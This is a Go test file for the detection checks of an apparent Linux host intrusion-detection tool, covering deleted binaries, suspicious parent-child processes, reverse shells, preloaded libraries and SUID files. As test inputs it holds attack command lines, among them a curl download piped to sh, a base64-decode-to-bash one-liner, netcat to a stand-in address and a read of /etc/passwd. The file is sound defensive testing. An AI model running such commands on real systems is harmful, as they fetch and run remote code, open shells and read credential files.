package checks

import (
	"reflect"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/collect"
)

// proc builds a process with sensible defaults for the fields a test ignores.
func proc(pid, ppid int, comm, exe, cmdline string) collect.Process {
	return collect.Process{PID: pid, PPID: ppid, User: "root", Comm: comm, Exe: exe, Cmdline: cmdline,
		FD0: "/dev/null", FD1: "/dev/null", FD2: "/dev/null"}
}

func facts(procs ...collect.Process) collect.Facts { return collect.Facts{Processes: procs} }

// runCheck runs one check by ID.
func runCheck(t *testing.T, id string, f collect.Facts) []Finding {
	t.Helper()
	for _, c := range All() {
		if c.ID() == id {
			return c.Run(f)
		}
	}
	t.Fatalf("no check %s", id)
	return nil
}

func TestChecksMetadata(t *testing.T) {
	want := map[string]string{"L1": "T1110", "L2": "T1070", "L3": "T1070.002", "P1": "T1070.004", "P2": "T1105", "P3": "T1505.003", "P4": "T1036.004", "P5": "T1059.004", "P6": "T1055.008", "P7": "T1055.001", "P8": "T1574.006", "P9": "T1564", "P10": "T1040", "P11": "T1055", "S5": "T1574.006", "S8": "T1554", "S9": "T1036.005", "S10": "T1222.002", "S11": "T1014", "A3": "T1548.001", "K1": "T1611", "K4": "T1133", "K5": "T1552.001"}
	got := map[string]string{}
	for _, c := range All() {
		got[c.ID()] = c.Technique()
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("checks = %v, want %v", got, want)
	}
}

func replaced(p collect.Process) collect.Process {
	p.Replaced = true
	return p
}

func TestP1DeletedExecutable(t *testing.T) {
	for _, tc := range []struct {
		name string
		p    collect.Process
		sev  Severity // empty means no finding
		key  string
	}{
		{"deleted in tmp", proc(10, 1, "x", "/tmp/.x (deleted)", "x"), High, "P1:/tmp/.x"},
		{"deleted in home", proc(10, 1, "x", "/home/u/bin/x (deleted)", "x"), High, "P1:/home/u/bin/x"},
		{"deleted by upgrade in usr", proc(10, 1, "sshd", "/usr/sbin/sshd (deleted)", "sshd"), Medium, "P1:/usr/sbin/sshd"},
		{"replaced by an update", replaced(proc(10, 1, "sshd", "/usr/sbin/sshd (deleted)", "sshd")), Low, "P1:/usr/sbin/sshd"},
		{"replaced outside the system folders", replaced(proc(10, 1, "x", "/tmp/.x (deleted)", "x")), High, "P1:/tmp/.x"},
		{"deployed over in opt", replaced(proc(10, 1, "acmed", "/opt/acme/bin/acmed (deleted)", "acmed")), Medium, "P1:/opt/acme/bin/acmed"},
		{"replaced in a hidden folder", replaced(proc(10, 1, "x", "/opt/.x/bin/x (deleted)", "x")), High, "P1:/opt/.x/bin/x"},
		{"deleted in opt, nothing there", proc(10, 1, "acmed", "/opt/acme/bin/acmed (deleted)", "acmed"), High, "P1:/opt/acme/bin/acmed"},
		{"deleted in lib", proc(10, 1, "x", "/lib/systemd/systemd-logind (deleted)", "x"), Medium, "P1:/lib/systemd/systemd-logind"},
		{"library-like name is not /lib/", proc(10, 1, "x", "/library/x (deleted)", "x"), High, "P1:/library/x"},
		{"memfd", proc(10, 1, "x", "/memfd:payload (deleted)", "x"), High, "P1:/memfd:payload"},
		{"kernel thread", proc(2, 0, "kthreadd", "", ""), "", ""},
		{"normal", proc(10, 1, "sshd", "/usr/sbin/sshd", "sshd"), "", ""},
		{"deleted only in the middle", proc(10, 1, "x", "/tmp/a (deleted) b", "x"), "", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := runCheck(t, "P1", facts(tc.p))
			if tc.sev == "" {
				if len(got) != 0 {
					t.Fatalf("unexpected findings: %+v", got)
				}
				return
			}
			if len(got) != 1 {
				t.Fatalf("got %d findings, want 1", len(got))
			}
			f := got[0]
			if f.Severity != tc.sev || f.Key != tc.key || f.CheckID != "P1" || f.Technique != "T1070.004" {
				t.Errorf("finding = %+v", f)
			}
			if f.Evidence["pid"] != "10" || f.Evidence["exe"] != tc.p.Exe {
				t.Errorf("evidence = %v", f.Evidence)
			}
			if !strings.Contains(f.Detail, "upgrade") {
				t.Errorf("detail should mention package upgrades: %q", f.Detail)
			}
		})
	}
}

func TestP2DeveloperToolsAreLow(t *testing.T) {
	for exe, want := range map[string]Severity{
		"/home/u/.nvm/versions/node/v22/bin/node":                    Low,
		"/root/.vscode-server/bin/1a2b/node":                         Low,
		"/home/u/.cargo/bin/tool":                                    Low,
		"/home/u/.nvm/versions/.x/miner":                             High,
		"/home/u/.cache/miner":                                       High,
		"/tmp/.vscode-server/node":                                   High,
		"/opt/.nvm/versions/node":                                    High,
		"/home/u/.cargo/bin/../../../tmp/x":                          High,
		"/app/.venv/bin/python3":                                     Low,
		"/srv/portal/.venv/bin/python":                               Low,
		"/tmp/.venv/bin/python":                                      High,
		"/srv/.x/.venv/bin/python":                                   High,
		"/home/u/.cache/puppeteer/chrome/linux-1/chrome":             Low,
		"/home/u/.cache/ms-playwright/chromium-1/chrome":             Low,
		"/home/u/.local/share/uv/python/cpython-3.12/bin/python3.12": Low,
		"/home/u/.cache/puppeteer/.x/chrome":                         High,
		"/tmp/.mount_ab12cd/usr/bin/app":                             Medium,
		"/tmp/.mount_Obsidi6jT6ik/obsidian":                          Medium,
		"/tmp/.mount_a-b12cdefgh/app":                                High,
		"/tmp/.mount_abcdefghijklm/app":                              High,
		"/tmp/.mount_ab12/usr/bin/app":                               High,
		"/tmp/.mount_ab12cd/.x/app":                                  High,
		"/tmp/go-build123456/b001/exe/main":                          Medium,
		"/tmp/go-buildx/b001/exe/main":                               High,
		"/tmp/go-build/main":                                         High,
		"/home/u/.local/bin/tool":                                    Medium,
		"/home/u/.local/bin/.x/tool":                                 High,
	} {
		got := runCheck(t, "P2", facts(proc(10, 1, "x", exe, "x")))
		if len(got) != 1 || got[0].Severity != want {
			t.Errorf("%s: got %+v, want one finding of %v", exe, got, want)
		}
	}
}

func TestP2RunsFromUnusualLocation(t *testing.T) {
	for _, tc := range []struct {
		exe  string
		fire bool
	}{
		{"/tmp/x", true},
		{"/tmp/.cache-update (deleted)", true},
		{"/var/tmp/payload", true},
		{"/dev/shm/a.out", true},
		{"/home/u/.cache/miner", true},
		{"/home/u/.local/share/x/tool", true},
		{"/opt/.hidden/run", true},
		{"/usr/bin/.real-bin", true},
		{"/usr/sbin/sshd", false},
		{"/home/nick/bin/my daemon", false},
		{"/tmpfiles/x", false},
		{"/opt/app/run.sh", false},
		{"/opt/app/v1.2/run", false},
		{"", false},
	} {
		t.Run(tc.exe, func(t *testing.T) {
			got := runCheck(t, "P2", facts(proc(10, 1, "x", tc.exe, "x")))
			if (len(got) == 1) != tc.fire || len(got) > 1 {
				t.Fatalf("exe %q: got %d findings, want fire=%v", tc.exe, len(got), tc.fire)
			}
			if tc.fire {
				if got[0].Severity != High || got[0].Key != "P2:"+strings.TrimSuffix(tc.exe, " (deleted)") {
					t.Errorf("finding = %+v", got[0])
				}
			}
		})
	}
}

func TestP3SuspiciousParentChild(t *testing.T) {
	for _, tc := range []struct {
		name        string
		parent, kid string
		kidCmd      string
		fire        bool
		sev         Severity
	}{
		{"nginx spawns sh", "nginx", "sh", "sh -c sleep 3600", true, Medium},
		{"apache spawns bash", "apache2", "bash", "bash -i", true, High},
		{"php-fpm versioned spawns curl", "php-fpm8.3", "curl", "curl http://x/y", true, High},
		{"postgres spawns python3", "postgres", "python3", "python3 -c x", true, High},
		{"java spawns nc", "java", "nc", "nc 1.2.3.4 80", true, High},
		{"node spawns perl", "node", "perl", "perl -e x", true, High},
		{"httpd spawns wget", "httpd", "wget", "wget x", true, High},
		{"mysqld spawns dash", "mysqld", "dash", "dash", true, High},
		{"php-fpm sendmail", "php-fpm8.3", "sh", "sh -c /usr/sbin/sendmail -t -i", true, Medium},
		{"java build", "java", "sh", "sh -c mvn package", true, Low},
		{"node converter", "node", "bash", "bash -c convert a.png b.jpg", true, Low},
		{"nginx download piped to shell", "nginx", "sh", "sh -c curl http://x/y|sh", true, High},
		{"java writes to tmp", "java", "sh", "sh -c echo hi > /tmp/x", true, High},
		{"tomcat decoder", "tomcat", "bash", "bash -c {echo,YQ==}|{base64,-d}|bash", true, High},
		{"java python one-liner", "java", "sh", "sh -c python3 -c import_os", true, High},
		{"java runs script with python", "java", "sh", "sh -c python3 report.py", true, Low},
		{"nginx spawns worker", "nginx", "nginx", "nginx: worker process", false, ""},
		{"nginx spawns non-tool", "nginx", "cat", "cat /etc/passwd", false, ""},
		{"sshd spawns bash", "sshd", "bash", "-bash", false, ""},
		{"systemd spawns sh", "systemd", "sh", "sh -c x", false, ""},
		{"bash spawns nginx", "bash", "nginx", "nginx", false, ""},
		{"php (not fpm) spawns sh", "php", "sh", "sh", false, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := facts(
				proc(1, 0, "systemd", "/usr/lib/systemd/systemd", "/sbin/init"),
				proc(100, 1, tc.parent, "/usr/sbin/"+tc.parent, tc.parent+": master"),
				proc(200, 100, tc.kid, "/usr/bin/"+tc.kid, tc.kidCmd),
			)
			got := runCheck(t, "P3", f)
			if (len(got) == 1) != tc.fire || len(got) > 1 {
				t.Fatalf("got %d findings, want fire=%v: %+v", len(got), tc.fire, got)
			}
			if !tc.fire {
				return
			}
			g := got[0]
			if g.Severity != tc.sev || g.Evidence["pid"] != "200" || g.Evidence["parent_pid"] != "100" ||
				g.Evidence["parent_comm"] != tc.parent || g.Evidence["comm"] != tc.kid {
				t.Errorf("finding = %+v, want severity %v", g, tc.sev)
			}
			if strings.Contains(g.Key, "200") || strings.Contains(g.Key, "100") {
				t.Errorf("key must not contain pids: %q", g.Key)
			}
		})
	}

	t.Run("missing parent and self parent", func(t *testing.T) {
		f := facts(proc(200, 999, "sh", "/bin/sh", "sh"), proc(300, 300, "sh", "/bin/sh", "sh"))
		if got := runCheck(t, "P3", f); len(got) != 0 {
			t.Errorf("unexpected: %+v", got)
		}
	})
}

func TestP4FakeKernelThread(t *testing.T) {
	for _, tc := range []struct {
		name         string
		exe, cmdline string
		fire         bool
	}{
		{"whole cmdline bracketed", "/usr/bin/sleep", "[kworker/0:2-events]", true},
		{"first token bracketed", "/usr/bin/bash", "[kworker/0:2-events] -c sleep 3600", true},
		{"deleted exe", "/tmp/.x (deleted)", "[kthreadd]", true},
		{"real kernel thread", "", "", false},
		{"kernel thread with bracketed name but no exe", "", "[kworker/0:2]", false},
		{"normal", "/usr/sbin/sshd", "sshd: /usr/sbin/sshd -D [listener]", false},
		{"bracket in the middle", "/usr/bin/x", "x [y]", false},
		{"only open bracket", "/usr/bin/x", "[kworker", false},
		{"lone bracket", "/usr/bin/x", "[", false},
		{"empty cmdline", "/usr/bin/x", "", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := runCheck(t, "P4", facts(proc(10, 1, "kworker/0:2", tc.exe, tc.cmdline)))
			if (len(got) == 1) != tc.fire || len(got) > 1 {
				t.Fatalf("got %d findings, want fire=%v", len(got), tc.fire)
			}
			if tc.fire && (got[0].Severity != High || got[0].Evidence["exe"] != tc.exe) {
				t.Errorf("finding = %+v", got[0])
			}
		})
	}
}

func TestP5ReverseShell(t *testing.T) {
	sock := "socket:[12345]"
	conn := collect.Socket{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 50512, PeerAddr: "203.0.113.7", PeerPort: 4444,
		Procs: []collect.SocketProc{{Name: "bash", PID: 10, FD: 255}}}
	listener := collect.Socket{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 22, PeerAddr: "0.0.0.0",
		Procs: []collect.SocketProc{{Name: "bash", PID: 10, FD: 3}}}
	udp := collect.Socket{Proto: "udp", State: "ESTAB", PeerAddr: "1.1.1.1", PeerPort: 53, Procs: []collect.SocketProc{{PID: 10}}}

	for _, tc := range []struct {
		name     string
		comm     string
		fd0, fd1 string
		socks    []collect.Socket
		fire     bool
		wantConn string
	}{
		{"bash fd0 and fd1", "bash", sock, sock, []collect.Socket{conn}, true, "10.0.0.5:50512 -> 203.0.113.7:4444 (ESTAB)"},
		{"sh fd1 only", "sh", "/dev/null", sock, nil, true, ""},
		{"nc fd0", "nc", sock, "/dev/null", []collect.Socket{conn}, true, "10.0.0.5:50512 -> 203.0.113.7:4444 (ESTAB)"},
		{"python3", "python3", sock, sock, nil, true, ""},
		{"perl", "perl", sock, sock, nil, true, ""},
		{"socat", "socat", sock, sock, nil, true, ""},
		{"prefers established over listener", "bash", sock, sock, []collect.Socket{listener, conn}, true, "10.0.0.5:50512 -> 203.0.113.7:4444 (ESTAB)"},
		{"ignores udp", "bash", sock, sock, []collect.Socket{udp}, true, ""},
		{"socket owned by another pid", "bash", sock, sock, []collect.Socket{{Proto: "tcp", State: "ESTAB", Procs: []collect.SocketProc{{PID: 99}}}}, true, ""},
		{"interactive shell on a tty", "bash", "/dev/pts/0", "/dev/pts/0", nil, false, ""},
		{"shell on pipes", "sh", "pipe:[1]", "pipe:[2]", nil, false, ""},
		{"only stderr is a socket", "bash", "/dev/null", "/dev/null", nil, false, ""},
		{"nginx on a socket", "nginx", sock, sock, nil, false, ""},
		{"sshd on a socket", "sshd", sock, sock, nil, false, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			p := proc(10, 1, tc.comm, "/usr/bin/"+tc.comm, tc.comm)
			p.FD0, p.FD1 = tc.fd0, tc.fd1
			f := facts(p)
			f.Sockets = tc.socks
			if tc.name == "only stderr is a socket" {
				f.Processes[0].FD2 = sock
			}
			got := runCheck(t, "P5", f)
			if (len(got) == 1) != tc.fire || len(got) > 1 {
				t.Fatalf("got %d findings, want fire=%v", len(got), tc.fire)
			}
			if !tc.fire {
				return
			}
			g := got[0]
			if g.Severity != Critical || g.Evidence["connection"] != tc.wantConn {
				t.Errorf("severity %s connection %q, want %q", g.Severity, g.Evidence["connection"], tc.wantConn)
			}
			if strings.Contains(g.Key, "10:") && strings.Contains(g.Key, ":50512") {
				t.Errorf("key must not contain the ephemeral port: %q", g.Key)
			}
		})
	}
}

func TestP5KeyUsesPeer(t *testing.T) {
	p := proc(10, 1, "bash", "/usr/bin/bash", "bash -i")
	p.FD0 = "socket:[1]"
	f := facts(p)
	f.Sockets = []collect.Socket{{Proto: "tcp", State: "ESTAB", LocalPort: 1234, PeerAddr: "203.0.113.7", PeerPort: 4444, Procs: []collect.SocketProc{{PID: 10}}}}
	got := runCheck(t, "P5", f)
	if len(got) != 1 || got[0].Key != "P5:bash:203.0.113.7:4444" {
		t.Errorf("got %+v", got)
	}
}

func TestP5SocketActivatedService(t *testing.T) {
	systemd := collect.SocketProc{Name: "systemd", PID: 1}
	listen := collect.Socket{Proto: "tcp", State: "LISTEN", LocalAddr: "127.0.0.1", LocalPort: 9191, Procs: []collect.SocketProc{systemd}}
	conn := func(holders ...collect.SocketProc) collect.Socket {
		return collect.Socket{Proto: "tcp", State: "ESTAB", LocalAddr: "127.0.0.1", LocalPort: 9191, PeerAddr: "127.0.0.1", PeerPort: 36136, Procs: holders}
	}
	me := collect.SocketProc{PID: 10}
	for _, tc := range []struct {
		name, comm, cmdline string
		ppid                int
		socks               []collect.Socket
		want                Severity
	}{
		{"script systemd accepted for", "python3", "/usr/bin/python3 /opt/worker/status.py", 1, []collect.Socket{listen, conn(me, systemd)}, Low},
		{"shell started by a socket unit", "bash", "/bin/bash /opt/worker/status.sh", 1, []collect.Socket{listen, conn(me, systemd)}, Critical},
		{"code on the command line", "python3", "python3 -c import", 1, []collect.Socket{listen, conn(me, systemd)}, Critical},
		{"script in a temporary folder", "python3", "python3 /tmp/x.py", 1, []collect.Socket{listen, conn(me, systemd)}, Critical},
		{"not started by systemd", "python3", "python3 /opt/worker/status.py", 55, []collect.Socket{listen, conn(me, systemd)}, Critical},
		{"connection systemd does not hold", "python3", "python3 /opt/worker/status.py", 1, []collect.Socket{listen, conn(me)}, Critical},
		{"the process listens itself (bind shell)", "python3", "python3 /opt/worker/status.py", 1,
			[]collect.Socket{{Proto: "tcp", State: "LISTEN", LocalPort: 9191, Procs: []collect.SocketProc{me}}, conn(me)}, Critical},
	} {
		t.Run(tc.name, func(t *testing.T) {
			p := proc(10, tc.ppid, tc.comm, "/usr/bin/"+tc.comm, tc.cmdline)
			p.FD0, p.FD1 = "socket:[1]", "socket:[1]"
			f := facts(p)
			f.Sockets = tc.socks
			got := runCheck(t, "P5", f)
			if len(got) != 1 || got[0].Severity != tc.want {
				t.Fatalf("got %+v, want one finding of severity %s", got, tc.want)
			}
			if tc.want == Low && got[0].Key != "P5:service:python3:9191" {
				t.Errorf("key = %q", got[0].Key)
			}
		})
	}
}

func TestP1ReplacedDeveloperTool(t *testing.T) {
	for _, tc := range []struct {
		exe      string
		replaced bool
		want     Severity
	}{
		{"/home/deploy/.cargo/bin/rg", true, Medium},
		{"/app/.venv/bin/python3", true, Medium},
		{"/home/deploy/.cargo/bin/rg", false, High},
		{"/home/deploy/.hidden/rg", true, High},
		{"/home/deploy/.cargo/bin/.x", true, High},
		{"/tmp/.venv/bin/python3", true, High},
	} {
		p := proc(10, 1, "x", tc.exe+" (deleted)", "x")
		p.Replaced = tc.replaced
		got := runCheck(t, "P1", facts(p))
		if len(got) != 1 || got[0].Severity != tc.want {
			t.Errorf("%s replaced=%v: got %+v, want %s", tc.exe, tc.replaced, got, tc.want)
		}
	}
}

func TestRunAllCleanHost(t *testing.T) {
	f := facts(
		proc(1, 0, "systemd", "/usr/lib/systemd/systemd", "/sbin/init"),
		proc(2, 0, "kthreadd", "", ""),
		proc(801, 1, "nginx", "/usr/sbin/nginx", "nginx: master process"),
		proc(802, 801, "nginx", "/usr/sbin/nginx", "nginx: worker process"),
		proc(900, 1, "sshd", "/usr/sbin/sshd", "sshd -D"),
	)
	if got := RunAll(f); len(got) != 0 {
		t.Errorf("clean host produced findings: %+v", got)
	}
	if got := RunAll(collect.Facts{}); len(got) != 0 {
		t.Errorf("empty facts produced findings: %+v", got)
	}
}

func TestRunAllSortsBySeverityThenCheckID(t *testing.T) {
	rev := proc(30, 1, "bash", "/usr/bin/bash", "bash -i")
	rev.FD0 = "socket:[9]"
	f := facts(
		proc(10, 1, "sshd", "/usr/sbin/sshd (deleted)", "sshd"), // P1 medium
		proc(11, 1, "x", "/tmp/.x (deleted)", "[kworker/0:1]"),  // P1 high, P2 high, P4 high
		rev, // P5 critical
	)
	got := RunAll(f)
	var order []string
	for _, g := range got {
		order = append(order, string(g.Severity)+":"+g.CheckID)
	}
	want := []string{"critical:P5", "high:P1", "high:P2", "high:P4", "medium:P1"}
	if !reflect.DeepEqual(order, want) {
		t.Errorf("order = %v, want %v", order, want)
	}
	for _, g := range got {
		if g.Evidence == nil || g.Key == "" || g.Title == "" || g.Detail == "" || g.Technique == "" {
			t.Errorf("incomplete finding: %+v", g)
		}
		if strings.Contains(g.Key, strconv.Itoa(30)+":") {
			t.Errorf("pid in key: %q", g.Key)
		}
	}
}

func TestSeverityRank(t *testing.T) {
	order := []Severity{Info, Low, Medium, High, Critical}
	for i := 1; i < len(order); i++ {
		if order[i].Rank() <= order[i-1].Rank() {
			t.Errorf("%s should outrank %s", order[i], order[i-1])
		}
	}
	if Severity("bogus").Rank() != 0 {
		t.Error("unknown severity should rank 0")
	}
}

func TestS5Preload(t *testing.T) {
	f := collect.Facts{Files: []collect.WatchedFile{
		{Path: "/etc/ld.so.preload", SHA256: "ab", Lines: []string{"/usr/lib/libx.so"}},
		{Path: "/etc/profile", SHA256: "cd", Lines: []string{"/usr/lib/libx.so"}},
	}}
	got := preload{}.Run(f)
	if len(got) != 1 || got[0].Severity != Critical || got[0].Key != "S5:ab" {
		t.Errorf("findings = %+v", got)
	}
	f.Files[0].Lines = nil
	if got := (preload{}).Run(f); len(got) != 0 {
		t.Errorf("empty preload flagged: %+v", got)
	}
}

func TestA3RiskySUID(t *testing.T) {
	for _, tc := range []struct {
		path string
		want bool
	}{
		{"/usr/bin/sudo", false},
		{"/tmp/.x", true},
		{"/home/deploy/sh", true},
		{"/usr/lib/.hidden/su", true},
		{"/var/www/html/x", true},
		{"/opt/app/bin/helper", false},
	} {
		got := riskySUID{}.Run(collect.Facts{SUID: []collect.SUIDFile{{Path: tc.path, Owner: "root", Mode: "4755"}}})
		if (len(got) == 1) != tc.want {
			t.Errorf("%s: %+v", tc.path, got)
		}
	}
}

func memFacts(procs []collect.Process, mem ...collect.ProcAnomaly) collect.Facts {
	f := facts(procs...)
	f.ProcMem = mem
	return f
}

func TestP6TracedProcess(t *testing.T) {
	for _, tc := range []struct {
		name, comm, tracer string
		sev                Severity
	}{
		{"gdb on an app", "myapp", "gdb", Low},
		{"strace on an app", "nginx", "strace", Low},
		{"unknown tracer", "myapp", "xyz", Medium},
		{"no tracer name", "myapp", "", Medium},
		{"strace on sshd", "sshd", "strace", High},
		{"unknown tracer on sudo", "sudo", "xyz", High},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := memFacts([]collect.Process{proc(10, 1, tc.comm, "/usr/sbin/"+tc.comm, tc.comm)},
				collect.ProcAnomaly{PID: 10, Kind: "traced", Flags: "77", Value: tc.tracer})
			got := runCheck(t, "P6", f)
			if len(got) != 1 || got[0].Severity != tc.sev || got[0].Evidence["tracer_pid"] != "77" {
				t.Fatalf("got %+v, want one %v finding", got, tc.sev)
			}
			if strings.Contains(got[0].Key, "10") && !strings.Contains(got[0].Key, "/usr/sbin/") {
				t.Errorf("key must not hold the pid: %q", got[0].Key)
			}
		})
	}
	t.Run("not traced, other kinds, unknown process", func(t *testing.T) {
		f := memFacts(nil, collect.ProcAnomaly{PID: 5, Kind: "library", Flags: "temp", Value: "/tmp/x.so"},
			collect.ProcAnomaly{PID: 6, Kind: "traced", Flags: "9", Value: "gdb"})
		if got := runCheck(t, "P6", f); len(got) != 1 || got[0].Severity != Low {
			t.Errorf("got %+v", got)
		}
	})
}

func TestP7OddLibraries(t *testing.T) {
	for _, tc := range []struct {
		name, comm, flags, path string
		sev                     Severity
	}{
		{"memfd in a daemon", "sshd", "memfd", "/memfd:x (deleted)", High},
		{"memfd in chrome", "chrome", "memfd", "/memfd:x", Low},
		{"java code cache under another name", "runner-app", "memfd,deleted", "/memfd:doublemapper (deleted)", Low},
		{"look-alike memfd name", "app", "memfd", "/memfd:doublemapper2", High},
		{"temp in a daemon", "nginx", "temp,deleted", "/tmp/evil.so (deleted)", High},
		{"temp in java", "java", "temp,deleted", "/tmp/libnetty-123.so (deleted)", Low},
		{"temp in python", "python3.12", "temp", "/tmp/x.so", Low},
		{"pyinstaller", "app", "temp", "/tmp/_MEI4gh2/libz.so", Low},
		{"dev shm in a daemon", "redis-server", "temp", "/dev/shm/a.so", High},
		{"hidden in venv", "python3", "hidden", "/app/.venv/lib/python3.12/site-packages/numpy/_m.so", Low},
		{"hidden in home", "app", "hidden", "/home/u/.local/lib/x.so", Medium},
		{".NET single-file app in home", "Runner.Worker", "hidden", "/home/runner/.net/Runner.Worker/abc/libcoreclr.so", Low},
		{".NET single-file app in tmp", "app", "temp,hidden", "/tmp/.net/app/abc/libcoreclr.so", Low},
		{"folder that only starts with .net", "app", "hidden", "/home/u/.network/x.so", Medium},
		{"hidden in tool folder", "app", "hidden", "/home/u/.nvm/versions/node/v22/lib/x.so", Low},
		{"hidden in opt", "app", "hidden", "/opt/.x/lib.so", High},
		{"deleted in opt", "app", "deleted", "/opt/app/lib/libfoo.so (deleted)", Medium},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := memFacts([]collect.Process{proc(10, 1, tc.comm, "/usr/bin/"+tc.comm, tc.comm)},
				collect.ProcAnomaly{PID: 10, Kind: "library", Flags: tc.flags, Value: tc.path})
			got := runCheck(t, "P7", f)
			if len(got) != 1 || got[0].Severity != tc.sev {
				t.Fatalf("got %+v, want one %v finding", got, tc.sev)
			}
			if strings.Contains(got[0].Key, "(deleted)") {
				t.Errorf("key: %q", got[0].Key)
			}
		})
	}
	t.Run("libffi memory file goes by the program file", func(t *testing.T) {
		for _, tc := range []struct {
			exe, path string
			sev       Severity
		}{
			{"/usr/bin/python3.9", "/memfd:libffi (deleted)", Low}, // firewalld on Red Hat
			{"/usr/bin/python3.9", "/memfd:x (deleted)", High},
			{"/usr/bin/python3.9 (deleted)", "/memfd:libffi (deleted)", High},
			{"/tmp/python3.9", "/memfd:libffi (deleted)", High},
			{"/usr/sbin/sshd", "/memfd:libffi (deleted)", High},
		} {
			f := memFacts([]collect.Process{proc(10, 1, "firewalld", tc.exe, "firewalld")},
				collect.ProcAnomaly{PID: 10, Kind: "library", Flags: "memfd,deleted", Value: tc.path})
			if got := runCheck(t, "P7", f); len(got) != 1 || got[0].Severity != tc.sev {
				t.Errorf("%s %s: got %+v, want %v", tc.exe, tc.path, got, tc.sev)
			}
		}
	})
	t.Run("one finding per process, worst library first, stable key", func(t *testing.T) {
		mk := func(n string) collect.Facts {
			return memFacts([]collect.Process{proc(10, 1, "nginx", "/usr/sbin/nginx", "nginx")},
				collect.ProcAnomaly{PID: 10, Kind: "library", Flags: "deleted", Value: "/opt/a/lib" + n + ".so (deleted)"},
				collect.ProcAnomaly{PID: 10, Kind: "library", Flags: "temp", Value: "/tmp/evil" + n + ".so"})
		}
		a, b := runCheck(t, "P7", mk("1")), runCheck(t, "P7", mk("22"))
		if len(a) != 1 || a[0].Severity != High || !strings.Contains(a[0].Title, "/tmp/evil1.so") || !strings.Contains(a[0].Title, "1 more") {
			t.Fatalf("got %+v", a)
		}
		if a[0].Key != b[0].Key {
			t.Errorf("keys differ for the same library with another number: %q %q", a[0].Key, b[0].Key)
		}
	})
}

func TestP8ProcessPreload(t *testing.T) {
	for _, tc := range []struct {
		name, value string
		sev         Severity
	}{
		{"jemalloc in system dir", "/usr/lib/aarch64-linux-gnu/libjemalloc.so.2", Low},
		{"jemalloc by bare name", "libjemalloc.so.2", Low},
		{"other bare name", "libfoo.so", Medium},
		{"other system lib", "/usr/lib/libfoo.so", Medium},
		{"tmp library", "/tmp/.x.so", High},
		{"dev shm", "/dev/shm/a.so", High},
		{"home library", "/home/u/lib.so", High},
		{"hidden folder elsewhere", "/opt/.x/lib.so", High},
		{"relative path traversal", "/usr/lib/../../tmp/x.so", High},
		{"unknown location", "/srv/data/x.so", High},
		{"two libraries, worst wins", "/usr/lib/libjemalloc.so.2:/tmp/x.so", High},
		{"separated by spaces", "libjemalloc.so.2 libfaketime.so.1", Low},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := memFacts([]collect.Process{proc(10, 1, "redis-server", "/usr/bin/redis-server", "redis-server")},
				collect.ProcAnomaly{PID: 10, Kind: "preload", Flags: "LD_PRELOAD", Value: tc.value})
			got := runCheck(t, "P8", f)
			if len(got) != 1 || got[0].Severity != tc.sev {
				t.Fatalf("got %+v, want one %v finding", got, tc.sev)
			}
		})
	}
	t.Run("empty value", func(t *testing.T) {
		f := memFacts(nil, collect.ProcAnomaly{PID: 10, Kind: "preload", Flags: "LD_PRELOAD", Value: "  "})
		if got := runCheck(t, "P8", f); len(got) != 0 {
			t.Errorf("got %+v", got)
		}
	})
}

// A collected file can claim any number of shells and sockets.
func TestReverseShellManySockets(t *testing.T) {
	var f collect.Facts
	const n = 60_000
	for i := range n {
		pid := i + 2
		f.Processes = append(f.Processes, collect.Process{PID: pid, PPID: 1, Comm: "python3", Exe: "/usr/bin/python3",
			Cmdline: "python3 /opt/a.py", FD0: "socket:[1]"})
		f.Sockets = append(f.Sockets, collect.Socket{Proto: "tcp", State: "ESTAB", LocalPort: 1 + i%60_000,
			Procs: []collect.SocketProc{{Name: "systemd", PID: 1}, {Name: "python3", PID: pid}}})
	}
	began := time.Now()
	if got := (reverseShell{}).Run(f); len(got) != n {
		t.Errorf("%d findings", len(got))
	}
	if d := time.Since(began); d > 5*time.Second {
		t.Errorf("took %s", d)
	}
}
